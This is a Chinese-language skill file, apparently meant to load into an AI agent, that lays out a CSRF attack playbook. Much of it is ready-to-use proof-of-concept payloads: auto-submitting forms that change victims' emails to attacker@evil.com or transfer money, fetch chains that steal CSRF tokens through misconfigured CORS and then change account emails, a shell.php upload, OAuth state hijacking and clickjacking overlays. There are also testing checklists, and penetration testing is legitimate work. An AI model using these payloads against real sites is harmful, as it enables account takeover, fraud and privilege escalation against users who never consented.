---
name: csrf-cross-site-request-forgery
description: >-
  CSRF——审查改变状态的 Web 流程时用。
category: web
layer: technique
tags: [technique, web, csrf, site, request]
---

# 技能：CSRF — 跨站请求伪造 — 攻击剧本

> **AI 加载指令**：专家级 CSRF：现代绕过向量（SameSite 缺口、自定义 header 缺陷、无 token 绕过）、JSON CSRF、multipart CSRF、与 XSS 串链。基础模型通常只给基础 CSRF，未覆盖 SameSite 边界与常见 token 实现缺陷。

## 0. 相关路由

- [cors cross origin misconfiguration](../cors-cross-origin-misconfiguration/SKILL.md) —— JSON 端点可被跨域读取时
- [jwt oauth token attacks](../jwt-oauth-token-attacks/SKILL.md) —— 登录/账号关联/回调绑定依赖 OAuth state 时

## 1. 核心概念

CSRF 利用受害者活动会话，**从攻击者的源**发起状态变更请求。条件：① 受害者已认证；② 服务器仅通过 cookie 识别会话；③ 攻击者能构造有效请求；④ cookie 跨域发送。

## 2. 寻找 CSRF 目标

高价值端点：Password/Email change（账户接管）、Add admin/change role（权限提升）、Bank/payment transfer（财务）、OAuth authorization（劫持流程）、Account deletion、2FA disable、SSH key/API key addition、Webhook configuration、Profile/contact info update

## 3. TOKEN 绕过技术

- **无 TOKEN**：表单无 token → 可直接利用。
- **TOKEN 未校验（最常见）**：`Remove the _csrf_token parameter entirely → 请求是否仍然成功？→ YES → 可直接绕过`。
- **TOKEN 绑定会话但不绑定用户**：`Log in as UserA → 获取 token`；`Log in as UserB in other browser → 获取 UserB 的 token`；`Use UserB's CSRF token in UserA's session（攻击者控制 UserB）→ 只校验存在不检查归属 → 绕过`。
- **TOKEN 仅在 Cookie 中**：`Set-Cookie: csrf=ATTACKER_CONTROLLED` → cookie 可由子域设置（cookie tossing）时设为已知值 → header + cookie 带同一 token = 绕过。
- **静态/可预测 TOKEN**：`Token = base64(username)`/`md5(session_id)` → 可逆；`Token = timestamp` → 可预测。
- **Double Submit Cookie（信任子域则破坏）**：`write cookies for .target.com from subdomain XSS or cookie tossing → Set csrf_cookie=CONTROLLED → Submit with X-CSRF-Token: CONTROLLED → header == cookie → 绕过`。

## 4. SAMESITE 绕过场景

**SameSite=Lax**（默认）：顶级 GET 导航发 cookie，跨站 iframe/form POST 不发。若状态变更端点接受 GET：
```html
<img src="https://target.com/account/delete?confirm=yes">
<script>document.location = 'https://target.com/transfer?to=attacker&amount=1000';</script>
```
**子域 XSS 绕过（Lax/Strict）**：`sub.target.com` 上的 XSS 是同站源 → 发 SameSite cookie：`window.location = 'https://target.com/account/modify?evil=true'`
**SameSite=None**：cookie 到处发送 → 经典 CSRF 适用。**cookie 刚签发 Lax 豁免**：Chrome 2 分钟例外（OAuth），cookie 刚设置时 Lax cookie 在跨站 POST 中发送 → 2 分钟内触发 CSRF（见 §12）。

## 5. CSRF 概念验证模板

简单表单 POST：
```html
<html><body><form id="csrf" action="https://target.com/account/email/change" method="POST">
<input type="hidden" name="email" value="attacker@evil.com">
<input type="hidden" name="confirm_email" value="attacker@evil.com">
</form><script>document.getElementById('csrf').submit();</script></body></html>
```
自动点击提交：
```html
<body onload="document.forms[0].submit()"><form action="https://target.com/transfer" method="POST">
<input name="to" value="attacker_account"><input name="amount" value="10000">
</form></body>
```
GET（img）：`<img src="https://target.com/api/v1/admin/delete-user?id=12345" style="display:none">`

带自定义 Header（XHR）：若 API 要求 `X-CSRF-Token` 但接受通配符 CORS 的 JSON，则 header 不起保护作用：
```javascript
var xhr = new XMLHttpRequest();
xhr.open("POST", "https://target.com/api/transfer");
xhr.setRequestHeader("Content-Type", "application/json");
xhr.withCredentials = true;
xhr.send('{"to":"attacker","amount":1000}');
```

## 6. JSON / MULTIPART CSRF

端点接受 `Content-Type: application/json` 时用带 CORS credentials 的 fetch()：
```javascript
fetch('https://target.com/api/v1/change-email', {method: 'POST', credentials: 'include',
  headers: {'Content-Type': 'application/json'}, body: JSON.stringify({email: 'attacker@evil.com'})});
```
要求 `Access-Control-Allow-Origin: https://attacker.com` 且 `Access-Control-Allow-Credentials: true`。无 fetch CORS 时表单只能发 `application/x-www-form-urlencoded`/`multipart/form-data`/`text/plain`。**Content-Type 降级**：若服务器把 `text/plain` 当 JSON：
```html
<form enctype="text/plain" method="POST" action="https://target.com/api"><input name='{"email":"attacker@evil.com","ignore":"' value='"}'></form>
```
结果主体：`{"email":"attacker@evil.com","ignore":"="}`。

Multipart（改 `Content-Type` 为 `multipart/form-data` 后仍有效）：
```html
<form method="POST" action="https://target.com/api/update" enctype="multipart/form-data"><input name="email" value="attacker@evil.com"></form>
```
**Flash Content-Type 操纵（旧有）**：Flash（2021 前）可跨域发任意 `Content-Type` 无需预检，对较老内部应用仍相关：
```actionscript
var req:URLRequest = new URLRequest("https://target.com/api/role");
req.method = "POST";
req.contentType = "application/json";
req.data = '{"role":"admin"}';
navigateToURL(req);
```
**fetch() no-cors**：可发简单请求但不能设 `application/json`（触发预检）或读响应。若服务器接受 `text/plain` 解析为 JSON：
```javascript
fetch('https://target.com/api/role', {method: 'POST', mode: 'no-cors', credentials: 'include',
  headers: {'Content-Type': 'text/plain'}, body: '{"role":"admin"}'});
```
**JSON 编码为 form-urlencoded**：后端处理 `role=admin&user_id=123` 与 `{"role":"admin","user_id":123}` 相同时，普通表单即可 CSRF，无需预检：
```html
<form action="https://target.com/api/role" method="POST"><input name="role" value="admin"><input name="user_id" value="123"></form>
```

## 7. CSRF + XSS 组合（TOKEN 绕过）

CSRF 防护牢固时，XSS 可绕过：
```javascript
var token = document.querySelector('input[name="csrf_token"]').value;
var xhr = new XMLHttpRequest();
xhr.open('POST', '/account/delete', true);
xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
xhr.send('confirm=yes&csrf_token=' + token);
```

## 8. OAUTH CSRF（缺少 state）

无 `state` → 授权上存在 CSRF：① 攻击者发起 OAuth 流程获取授权码；② 兑换前停止（捕获带 code 的回调 URL）；③ 发 `https://target.com/oauth/callback?code=ATTACKER_CODE`；④ 受害者兑换攻击者的 code → 账号关联到攻击者 OAuth 提供方。影响：攻击者可以受害者身份登录。

## 9. CSRF 测试清单

```text
□ 完全移除 CSRF token → 请求是否仍然成功？
□ token 改成随机值 → 请求是否仍然成功？
□ 使用另一用户会话的 token → 请求是否仍然成功？
□ 检查 POST 端点是否存在 GET 版本
□ 检查会话 cookie 的 SameSite 属性
□ 改变 Content-Type（json → form → text/plain）后是否仍能处理
□ 检查 CORS：Access-Control-Allow-Credentials: true？配合通配符或攻击者源 → 可利用的 JSON CSRF
□ 检查 OAuth 流程是否缺少 state 参数
□ 基于 referrer 防护：发送不带 Referer header 的请求
□ 基于 referrer 防护：在 referer 中伪造子域
```

## 10. 客户端路径遍历到 CSRF（CSPT2CSRF）

`Normal flow: Frontend fetches /api/user/PROFILE_ID/settings`；`Attack: Set PROFILE_ID to ../../admin/dangerous-action`；`Result: 前端 fetch() 携带受害者 cookie 命中 /api/admin/dangerous-action，路径遍历转为 CSRF 且无需 token`。
Multipart 文件上传 CSRF：
```javascript
var formData = new FormData();
formData.append("file", new Blob(["malicious content"], {type: "text/plain"}), "shell.php");
formData.append("action", "upload");
fetch("https://target.com/upload", {method: "POST", credentials: "include", body: formData});
```

| 方面 | 传统 CSRF | CSPT2CSRF |
|---|---|---|
| 源 | 攻击者的站点 | 同源 JavaScript |
| Token 绕过 | 需要伪造 token | 无需 token（同源） |
| SameSite | 被 Strict 阻止 | 绕过（同站！） |
| 检测 | 标准 CSRF 检查 | 需对路径片段做输入校验 |

## 11. SAMESITE=LAX 高级绕过

**11.1 `window.open()` 顶级导航（2 分钟窗口）**：Chrome Lax+POST 例外 —— cookie 最近 2 分钟内设置（OAuth）时 Lax cookie 在跨站 POST 中发送：
```javascript
window.open('https://target.com/login');
setTimeout(() => {
    const form = document.createElement('form');
    form.method = 'POST';
    form.action = 'https://target.com/account/change-email';
    form.innerHTML = '<input name="email" value="attacker@evil.com">';
    document.body.appendChild(form);
    form.submit();
}, 5000);
```
**11.2 302 重定向链**：Lax cookie 在顶级 GET 导航中发送：① 攻击者 → 302 to `https://target.com/transfer?to=attacker&amount=1000`；② 浏览器跟随 → 发 Lax cookie；③ 接受 GET → CSRF 成功。

**11.3 方法覆盖（伪装 GET 的 POST）**：`GET /account/delete?_method=DELETE&confirm=yes`、`GET /transfer?_method=POST&to=attacker&amount=1000`、`X-HTTP-Method-Override: POST`、`X-Method-Override: DELETE`、`_method=PUT (Rails, Laravel, Symfony)`。Lax 允许该 GET → 框架当作 POST/DELETE → 在"仅 POST"端点实施 CSRF。

## 12. CSRF + CORS 配置错误链

反射 Origin + Credentials：① Target reflects Origin in ACAO；② `Access-Control-Allow-Credentials: true`；③ 攻击者页面从 `https://evil.com` 发带 credentials 的 fetch()；④ 响应可读 → 提取 CSRF token；⑤ 携带 token 发起第二次请求 → 绕过所有防御。
```javascript
fetch('https://target.com/api/profile', {credentials: 'include'})
  .then(r => r.json())
  .then(data => fetch('https://target.com/api/change-email', {
      method: 'POST', credentials: 'include',
      headers: {'Content-Type': 'application/json', 'X-CSRF-Token': data.csrf_token},
      body: JSON.stringify({email: 'attacker@evil.com'})
  }));
```
子域 XSS → CORS → CSRF：`*.target.com` 在 CORS 白名单且子域有 XSS：① 利用 `blog.target.com` 的 XSS；② 访问 `api.target.com` API；③ 从响应读 token；④ 携带 token 提交状态变更请求。

## 13. CSRF TOKEN 固定（会话前 token）

```text
1. Attacker visits target.com → receives CSRF token T1
2. 强制受害者浏览器使用 T1：a. 子域 cookie tossing；b. CRLF injection 设置 csrf_cookie
3. Victim logs in — CSRF token unchanged
4. 携带已知 T1 提交 CSRF 请求 → 成功
```
```text
□ 以未认证身份获取 CSRF token
□ 登录 —— token 是否改变？
□ 未改变 → token 固定：认证前 token 认证后仍可用
□ 在针对已认证端点的 CSRF PoC 中使用认证前 token
```

## 14. 点击劫持与 UI 覆盖层（CSRF 绕过）

> **归并说明**：`clickjacking` 的判据与正文已并入本节，该技能目录保留为路由页。当 CSRF 防护牢固但状态变更页面可被 iframe 嵌套时，用 UI 覆盖层让点击落在同源 iframe 内的目标按钮上。

**14.1 检测可嵌入性**：`X-Frame-Options: DENY` → 不可嵌入；`SAMEORIGIN` → 仅同源；`ALLOW-FROM uri` → 已弃用；（头缺失）→ 可嵌入；`CSP frame-ancestors 'none'/'self'/来源` → 优先于 XFO，缺失 → 可嵌入。反帧脚本 `if (top.location.hostname !== self.location.hostname) top.location.href = self.location.href;` 未配 `frame-ancestors` 时可绕过。验证：目标页放进 `<iframe src="…">` 能加载即具备前置条件。

**14.2 攻击流程**：① 页面可被 iframe 嵌套（无 XFO/frame-ancestors）；② 透明 iframe 覆盖诱饵 UI；③ 点击诱饵实际点在隐藏 iframe 内同源按钮上；④ 请求源自 iframe 内同源上下文 → 绕过 token。基础形态：透明 iframe + 定位诱饵按钮（`opacity:0.0001; z-index`）；多步用两次点击、每步重定位 iframe；`drag-and-drop` 变体借 HTML5 拖放把 token/数据带出。

**14.3 绕过反帧**：`sandbox="allow-forms allow-scripts"`（不带 `allow-top-navigation`）阻止 `top !== self` 跳转；仅依赖 `ALLOW-FROM` 时 Chrome/Safari 忽略 → 仍可嵌入；`SAMEORIGIN` 下用可嵌入的同源页面（无 XFO）双重嵌入目标。

**14.4 高价值目标**：账号删除、邮箱/密码修改、管理面板、支付确认、OAuth「允许」、禁用 2FA、API key/Webhook 配置等单次点击动作。
```text
□ 检查敏感页 X-Frame-Options 与 CSP frame-ancestors
□ 创建 iframe PoC 验证页面加载
□ 反帧脚本尝试 sandbox 绕过；跨浏览器核对 ALLOW-FROM
□ 认证/未认证各测一次；多步操作构建多次点击 PoC
□ 两者皆缺失 → 「经 iframe 绕过 CSRF」候选，仍需完成状态变更验证
```
